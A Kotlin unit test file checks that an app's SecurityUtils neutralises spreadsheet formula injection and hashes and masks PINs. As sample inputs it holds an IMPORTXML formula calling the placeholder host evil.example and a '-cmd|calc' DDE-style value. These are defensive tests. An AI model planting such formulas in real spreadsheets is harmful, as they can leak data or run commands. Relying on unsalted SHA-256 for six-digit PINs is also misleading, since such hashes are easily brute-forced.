package com.example

import com.example.data.SecurityUtils
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Test

class SecurityUtilsTest {

    @Test
    fun sanitizeForSheet_neutralizesFormulaPrefixes() {
        val payload = "=IMPORTXML(\"https://evil.example\",\"//a\")"
        val sanitized = SecurityUtils.sanitizeForSheet(payload, 500, "-")
        assertFalse(sanitized.startsWith("="))
        assertEquals("'=IMPORTXML(\"https://evil.example\",\"//a\")", sanitized)

        assertEquals("'+123", SecurityUtils.sanitizeForSheet("+123", 80, "(Anonim)"))
        assertEquals("'-cmd|calc", SecurityUtils.sanitizeForSheet("-cmd|calc", 80, "(Anonim)"))
        assertEquals("'@SUM(1,1)", SecurityUtils.sanitizeForSheet("@SUM(1,1)", 80, "(Anonim)"))
    }

    @Test
    fun sanitizeForSheet_stripsControlCharsAndFallsBackWhenEmpty() {
        assertEquals("-", SecurityUtils.sanitizeForSheet("   \u0000\n  ", 500, "-"))
        assertEquals("Pelayanan baik", SecurityUtils.sanitizeForSheet("Pelayanan\n\t  baik\u0000", 500, "-"))
    }

    @Test
    fun pinHashingAndMasking_neverExposesRawPin() {
        val hash1 = SecurityUtils.sha256Pin("482910")
        val hash2 = SecurityUtils.sha256Pin("482910")
        val hash3 = SecurityUtils.sha256Pin("482911")

        assertEquals(64, hash1.length)
        assertEquals(hash1, hash2)
        assertNotEquals(hash1, hash3)
        assertFalse(hash1.contains("482910"))

        assertEquals("••••10", SecurityUtils.maskPin("482910"))
    }
}
